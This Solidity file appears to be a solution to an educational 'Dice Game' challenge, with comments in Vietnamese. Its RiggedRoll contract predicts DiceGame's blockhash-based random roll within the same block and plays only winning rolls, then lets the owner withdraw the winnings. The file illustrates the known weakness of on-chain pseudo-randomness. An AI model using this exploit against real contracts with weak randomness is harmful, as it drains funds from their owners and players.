pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    DiceGame public diceGame;
    // Số ETH tối thiểu DiceGame yêu cầu cho mỗi lượt
    uint256 public constant ROLL_AMOUNT = 0.002 ether;

    ///////////////////
    /// Constructor ///
    ///////////////////

    // Lưu địa chỉ DiceGame cần "hack"; deployer là owner ban đầu
    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    // Nhận ETH gửi thẳng vào (để nạp vốn và nhận tiền thưởng từ DiceGame)
    receive() external payable {}

    // Tính trước kết quả giống hệt DiceGame (cùng block, cùng nonce); chỉ gọi rollTheDice khi chắc thắng
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_AMOUNT) revert NotEnoughETH(ROLL_AMOUNT, available);

        bytes32 prevHash = blockhash(block.number - 1);
        uint256 nonce = diceGame.nonce();
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;
        console.log("\t", "   Rigged Roll predicted:", roll);

        if (roll > 5) revert NotWinningRoll(roll);
        diceGame.rollTheDice{ value: ROLL_AMOUNT }();
    }

    // Chỉ owner: rút `_amount` wei từ contract về địa chỉ `_addr`
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);
        (bool success, ) = payable(_addr).call{ value: _amount }("");
        require(success, "Withdraw failed");
    }
}
